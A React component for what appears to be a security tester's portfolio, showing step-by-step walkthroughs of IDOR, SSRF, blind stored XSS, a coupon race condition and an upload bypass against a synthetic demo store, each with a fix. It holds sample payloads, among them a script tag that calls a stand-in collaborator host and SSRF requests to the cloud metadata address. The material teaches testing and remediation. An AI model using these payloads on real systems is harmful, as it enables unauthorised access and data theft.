import { useState } from "react";
import { Plus } from "lucide-react";
import { Section, Reveal } from "@/components/ui/section";

type Row = { k: string; v: string; hit?: boolean };
type Mock =
  | { kind: "browser"; url: string; rows: Row[]; cap: string }
  | { kind: "ui"; rows: Row[]; cap: string }
  | { kind: "code"; lines: string[]; cap: string };
type Step = { h4: string; p: string; mock: Mock };
type Walk = { tag: string; name: string; sev: "High" | "Critical"; scene: string; steps: Step[]; fix: string };

const walks: Walk[] = [
  {
    tag: "Access",
    name: "IDOR — reading another user's order",
    sev: "High",
    scene:
      "On the demo store, each customer can open their own order receipt. The receipt is fetched by a numeric id in the URL — and the server never checks that the order belongs to the logged-in user. That missing ownership check is the whole bug.",
    fix: "enforce object ownership server-side — the record's owner must equal the authenticated user before it is returned.",
    steps: [
      {
        h4: "Open your own order and note the pattern",
        p: "Logged in as ava@example.test, you view your receipt. The identifier sits in plain sight in the address bar — sequential, guessable.",
        mock: { kind: "browser", url: "demo.shopline.test/account/orders?id=[[1042]]", rows: [{ k: "Order", v: "#SL-1042" }, { k: "Account", v: "Ava Reed (you)" }, { k: "Total", v: "$74.00" }], cap: "Illustrative mockup — synthetic app, not a real target" },
      },
      {
        h4: "Decrement the identifier",
        p: "Change id=1042 to id=1041 and re-send. If the server enforced ownership it would answer 403 Forbidden. Here it returns 200 with someone else's receipt.",
        mock: { kind: "code", lines: ["# request (edited in an intercepting proxy)", "GET /account/orders?id=[[1041]] HTTP/1.1", "Host: demo.shopline.test", "Cookie: session=<ava's own session>", "", "# response", "> HTTP/1.1 200 OK", '{ "order":"SL-1041", "name":"[[Marcus Cole]]",', '  "email":"[[m.cole@example.test]]", "total":"$248.00" }'], cap: "Synthetic request/response — invented data" },
      },
      {
        h4: "Confirm it is another account, then measure the range",
        p: "The returned name and email are not yours — that confirms the finding. Walking the id up and down maps how many records are reachable. For the report you would stop at proof and record the impact, never harvest live data.",
        mock: { kind: "ui", rows: [{ k: "Order", v: "#SL-1041 — not your account", hit: true }, { k: "Name", v: "Marcus Cole", hit: true }, { k: "Email", v: "m.cole@example.test", hit: true }], cap: "Illustrative — the \"someone else's data\" result" },
      },
    ],
  },
  {
    tag: "Injection",
    name: "SSRF — reaching an internal endpoint",
    sev: "Critical",
    scene:
      "The demo store lets a merchant register a webhook URL for order events. The server fetches that URL — so if it doesn't restrict the destination, it can be steered at systems only the server can reach.",
    fix: "allow-list destinations, resolve-then-validate against internal ranges, and block redirects to private addresses.",
    steps: [
      {
        h4: "Find the feature that fetches a URL for you",
        p: "Merchant settings accept a callback address. The browser never loads it — the server does, from inside the network.",
        mock: { kind: "browser", url: "demo.shopline.test/settings/webhooks", rows: [{ k: "Webhook URL", v: "https://my-shop.example/hooks" }, { k: "Trigger", v: "order.created" }], cap: "Illustrative mockup — synthetic app" },
      },
      {
        h4: "Point it at a listener you control",
        p: "Set the URL to an out-of-band collaborator host and trigger the event. A callback from the server's IP proves the server makes the request — the precondition for SSRF.",
        mock: { kind: "code", lines: ["POST /settings/webhooks HTTP/1.1", "Host: demo.shopline.test", "", "url=[[https://oob.collab.example/probe]]", "", "# collaborator log", "DNS + HTTP hit from [[203.0.113.10]]  (server egress, not your IP)"], cap: "Synthetic — RFC 5737 example address" },
      },
      {
        h4: "Probe internal-only destinations",
        p: "Now aim at addresses the server can reach but you cannot — cloud metadata or loopback services. A useful response where the internet would time out demonstrates internal reach. Scope and rules of engagement bound how far this goes.",
        mock: { kind: "code", lines: ["url=[[http://169.254.169.254/latest/meta-data/]]", "# response body relayed back through the webhook preview", "> 200 iam/  hostname  instance-id ..."], cap: "Illustrative link-local address — no real metadata shown" },
      },
    ],
  },
  {
    tag: "Injection",
    name: "Blind stored XSS — firing in an admin panel",
    sev: "High",
    scene:
      "A shopper can set a display name. Staff later see that name in a back-office console. If the name is stored raw and rendered without encoding, the shopper's markup runs in the staff member's browser — somewhere the shopper can't see.",
    fix: "context-aware output encoding at every sink, plus a strict Content-Security-Policy as defence in depth.",
    steps: [
      {
        h4: "Plant a tagged, call-home payload",
        p: "In the display-name field, submit a script that loads a uniquely-tagged resource from a collaborator, so a hit tells you exactly which sink rendered it.",
        mock: { kind: "code", lines: ["Display name:", "[[\"><script src=//oob.collab.example/x?id=name-field></script>]]"], cap: "Synthetic payload against the demo app only" },
      },
      {
        h4: "Wait for it to render somewhere you can't reach",
        p: "You never load the admin console — but when staff open the customer list, the stored name executes in their session and the tagged resource is requested.",
        mock: { kind: "browser", url: "demo.shopline.test/admin/customers  (staff view)", rows: [{ k: "Customer", v: "<payload executes here>", hit: true }, { k: "Since", v: "Aug 2026" }], cap: "Illustrative — the back-office sink you cannot see directly" },
      },
      {
        h4: "Confirm from the callback",
        p: "The collaborator logs the tagged hit — proof the payload stored and executed in a privileged context. A real report stops at that proof of execution; it does not pivot into staff accounts.",
        mock: { kind: "code", lines: ["# collaborator log", "GET /x?id=[[name-field]]  referer: [[/admin/customers]]", "> stored XSS confirmed, fires in staff context"], cap: "Synthetic callback log" },
      },
    ],
  },
  {
    tag: "Logic",
    name: "Race condition — redeeming a one-time coupon twice",
    sev: "High",
    scene:
      "A coupon is meant to work once. The code checks \"is it unused?\" and then marks it used — but those are two separate steps. Fire many redemptions in the same instant and several pass the check before any of them flips the flag.",
    fix: "make check-and-consume atomic — a single conditional update, a row lock, or a unique constraint on redemption.",
    steps: [
      {
        h4: "Establish the single-use rule",
        p: "Redeem the coupon once, normally. A second attempt is rejected — the intended behaviour.",
        mock: { kind: "code", lines: ["POST /cart/coupon   code=[[WELCOME10]]   200 applied", "POST /cart/coupon   code=WELCOME10   # 400 already used"], cap: "Synthetic sequential requests" },
      },
      {
        h4: "Send many redemptions simultaneously",
        p: "With a fresh coupon, dispatch a tight parallel burst (single-packet timing) so they all arrive during the same check-then-update window.",
        mock: { kind: "code", lines: ["# 20 requests released together", "POST /cart/coupon  code=[[SAVE20]]   x20  (parallel)"], cap: "Illustrative timing burst" },
      },
      {
        h4: "Observe the limit breached",
        p: "Instead of one success, several apply — the discount stacks well past \"once\", proving the check and the update were not atomic.",
        mock: { kind: "ui", rows: [{ k: "Expected", v: "1 x discount" }, { k: "Actual", v: "6 x discount applied", hit: true }], cap: "Illustrative result on the demo cart" },
      },
    ],
  },
  {
    tag: "Upload",
    name: "Unrestricted upload — content-type trust bypass",
    sev: "High",
    scene:
      "The avatar upload says \"images only\", but it decides by trusting the browser-supplied Content-Type and the file extension — both of which the client fully controls. Trusting client-declared type is the flaw.",
    fix: "validate real content (magic bytes), re-encode images, store outside the web root, and serve with a fixed safe type.",
    steps: [
      {
        h4: "Baseline a normal upload",
        p: "A real PNG uploads fine and is served back from a predictable path.",
        mock: { kind: "code", lines: ['POST /account/avatar   filename="me.png"   Content-Type: image/png', "> 200  served at /uploads/av/me.png"], cap: "Synthetic upload flow" },
      },
      {
        h4: "Send a non-image but declare it an image",
        p: "Upload a different file type while keeping Content-Type: image/png and an image-looking name. If validation only reads those, it accepts the file.",
        mock: { kind: "code", lines: ["POST /account/avatar", 'filename="[[note.png]]"   Content-Type: [[image/png]]', "# body is not actually image data", "> 200 accepted"], cap: "Illustrative — no real payload shown" },
      },
      {
        h4: "Confirm where it lands and how it's served",
        p: "Retrieve the stored file and check the response — is it served inside the web root, with what type and headers? That determines the real impact, which you then document for the fix.",
        mock: { kind: "ui", rows: [{ k: "Validation", v: "Passed on declared type only", hit: true }, { k: "Impact", v: "Depends on serve path & handling" }], cap: "Illustrative outcome summary" },
      },
    ],
  },
];

function Accent({ text }: { text: string }) {
  const parts = text.split(/(\[\[.*?\]\])/g);
  return (
    <>
      {parts.map((seg, i) =>
        seg.startsWith("[[") ? (
          <mark key={i} className="rounded-sm bg-accent/15 px-1 text-accent">{seg.slice(2, -2)}</mark>
        ) : (
          <span key={i}>{seg}</span>
        )
      )}
    </>
  );
}

function CodeMock({ lines, cap }: { lines: string[]; cap: string }) {
  return (
    <figure className="mt-3 overflow-hidden rounded-lg border border-line bg-black shadow-lg">
      <pre className="overflow-x-auto p-4 font-mono text-[0.8rem] leading-relaxed text-muted">
        {lines.map((line, i) => {
          const t = line.replace(/^\s+/, "");
          if (t.startsWith("#")) return <div key={i} className="text-faint"><Accent text={line} /></div>;
          if (t.startsWith(">")) return <div key={i} className="text-[#7fb888]"><Accent text={line.replace(/>\s?/, "")} /></div>;
          return <div key={i}><Accent text={line} /></div>;
        })}
      </pre>
      <figcaption className="border-t border-line bg-surface px-4 py-2 font-mono text-[0.68rem] text-faint">
        <span className="text-accent/70">&#9622; </span>{cap}
      </figcaption>
    </figure>
  );
}

function RowsMock({ rows }: { rows: Row[] }) {
  return (
    <div className="flex flex-col gap-2">
      {rows.map((r, i) => (
        <div
          key={i}
          className={`flex items-center justify-between gap-4 rounded border px-3.5 py-2.5 ${
            r.hit ? "border-accent/40 bg-accent/10" : "border-line bg-surface"
          }`}
        >
          <span className="font-mono text-[0.68rem] uppercase tracking-wide text-faint">{r.k}</span>
          <span className={`text-sm font-medium ${r.hit ? "text-accent" : "text-foreground"}`}>{r.v}</span>
        </div>
      ))}
    </div>
  );
}

function BrowserMock({ url, rows, cap }: { url: string; rows: Row[]; cap: string }) {
  return (
    <figure className="mt-3 overflow-hidden rounded-lg border border-line bg-black shadow-lg">
      <div className="flex items-center gap-1.5 border-b border-line bg-surface2 px-3 py-2.5">
        <span className="h-2.5 w-2.5 rounded-full bg-line" />
        <span className="h-2.5 w-2.5 rounded-full bg-line" />
        <span className="h-2.5 w-2.5 rounded-full bg-line" />
        <span className="ml-2 flex-1 truncate rounded-full border border-line bg-black px-3 py-1.5 font-mono text-[0.72rem] text-muted">
          <Accent text={url} />
        </span>
      </div>
      <div className="p-4">
        <RowsMock rows={rows} />
      </div>
      <figcaption className="border-t border-line bg-surface px-4 py-2 font-mono text-[0.68rem] text-faint">
        <span className="text-accent/70">&#9622; </span>{cap}
      </figcaption>
    </figure>
  );
}

function MockView({ mock }: { mock: Mock }) {
  if (mock.kind === "code") return <CodeMock lines={mock.lines} cap={mock.cap} />;
  if (mock.kind === "browser") return <BrowserMock url={mock.url} rows={mock.rows} cap={mock.cap} />;
  return (
    <figure className="mt-3 overflow-hidden rounded-lg border border-line bg-black shadow-lg">
      <div className="p-4">
        <RowsMock rows={mock.rows} />
      </div>
      <figcaption className="border-t border-line bg-surface px-4 py-2 font-mono text-[0.68rem] text-faint">
        <span className="text-accent/70">&#9622; </span>{mock.cap}
      </figcaption>
    </figure>
  );
}

function WalkCard({ walk, open, onToggle }: { walk: Walk; open: boolean; onToggle: () => void }) {
  const sevClass =
    walk.sev === "Critical"
      ? "text-[#ff9b8f] border-[#5c2f2a] bg-[#ff5a46]/10"
      : "text-[#ffc06b] border-[#5a4420] bg-[#ffa028]/10";
  return (
    <div className={`overflow-hidden rounded-lg border bg-surface transition-colors ${open ? "border-accent/50" : "border-line"}`}>
      <button
        type="button"
        onClick={onToggle}
        className="flex w-full items-center gap-3 px-5 py-4 text-left"
        aria-expanded={open}
      >
        <span className="rounded bg-accent px-2 py-1 font-mono text-[0.62rem] font-semibold uppercase tracking-wider text-black">
          {walk.tag}
        </span>
        <span className="flex-1 text-base font-semibold leading-snug md:text-lg">{walk.name}</span>
        <span className={`shrink-0 rounded border px-2 py-1 font-mono text-[0.6rem] font-semibold uppercase tracking-wider ${sevClass}`}>
          {walk.sev}
        </span>
        <Plus className={`h-4 w-4 shrink-0 text-faint transition-transform duration-300 ${open ? "rotate-45" : ""}`} />
      </button>

      {open && (
        <div className="border-t border-line px-5 pb-8 pt-6">
          <p className="mb-8 max-w-3xl border-l-2 border-accent/50 pl-4 leading-relaxed text-muted">{walk.scene}</p>

          <ol className="flex flex-col gap-8">
            {walk.steps.map((s, i) => (
              <li key={i} className="grid grid-cols-[1.9rem_1fr] gap-x-4">
                <span className="flex h-8 w-8 items-center justify-center rounded-full border border-accent/60 font-mono text-sm font-semibold text-accent">
                  {i + 1}
                </span>
                <div className="grid gap-x-10 gap-y-1 md:grid-cols-[minmax(0,30ch)_minmax(0,1fr)] md:items-start">
                  <div>
                    <h4 className="mb-1.5 mt-1 font-semibold">{s.h4}</h4>
                    <p className="text-[0.94rem] leading-relaxed text-muted">{s.p}</p>
                  </div>
                  <div className="md:pt-1">
                    <MockView mock={s.mock} />
                  </div>
                </div>
              </li>
            ))}
          </ol>

          <p className="mt-6 max-w-3xl rounded-md border border-line bg-surface2 px-4 py-3 font-mono text-[0.86rem] leading-relaxed text-muted">
            <span className="font-medium text-accent">Fix</span> — {walk.fix}
          </p>
        </div>
      )}
    </div>
  );
}

export default function Walkthroughs() {
  const [openIndex, setOpenIndex] = useState(0);

  return (
    <Section
      id="walkthroughs"
      label="Walkthroughs"
      wide
      sub="High and critical-severity issues I've identified across real client engagements — web, API and mobile. The findings themselves are under NDA, so each technique is reproduced step-by-step on a demo app I built, demo.shopline.test. Client identities, findings and evidence stay under NDA — the technique is real, the target is not."
    >
      <div className="flex flex-col gap-4">
        {walks.map((w, i) => (
          <Reveal key={w.name} delay={i * 0.03}>
            <WalkCard walk={w} open={openIndex === i} onToggle={() => setOpenIndex(openIndex === i ? -1 : i)} />
          </Reveal>
        ))}
      </div>
    </Section>
  );
}
